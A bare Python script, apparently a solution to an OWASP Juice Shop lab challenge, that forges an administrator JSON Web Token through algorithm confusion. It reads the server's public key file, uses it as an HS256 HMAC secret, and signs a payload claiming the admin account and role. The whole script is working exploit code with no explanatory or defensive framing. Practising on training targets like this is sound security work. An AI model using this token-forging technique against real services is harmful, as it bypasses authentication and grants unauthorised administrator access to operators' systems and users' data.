import base64, json, hmac, hashlib

def b64url(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

with open("jwt.pub", "rb") as f:
    secret = f.read()

header = {"alg": "HS256", "typ": "JWT"}
payload = {
    "data": {
        "id": 1,
        "username": "",
        "email": "admin@juice-sh.op",
        "role": "admin",
        "deluxeToken": "",
        "lastLoginIp": "0.0.0.0",
        "profileImage": "/assets/public/images/uploads/default.svg",
        "isActive": True,
        "createdAt": "2026-12-21 17:50:12.913 +00:00",
        "updatedAt": "2026-12-21 17:50:12.913 +00:00",
        "deletedAt": None
    },
    "bid": 6,
    "iat": 1797875425
}

segments = [
    b64url(json.dumps(header, separators=(",", ":")).encode()),
    b64url(json.dumps(payload, separators=(",", ":")).encode())
]
signing_input = ".".join(segments).encode()
signature = hmac.new(secret, signing_input, hashlib.sha256).digest()
segments.append(b64url(signature))

print(".".join(segments))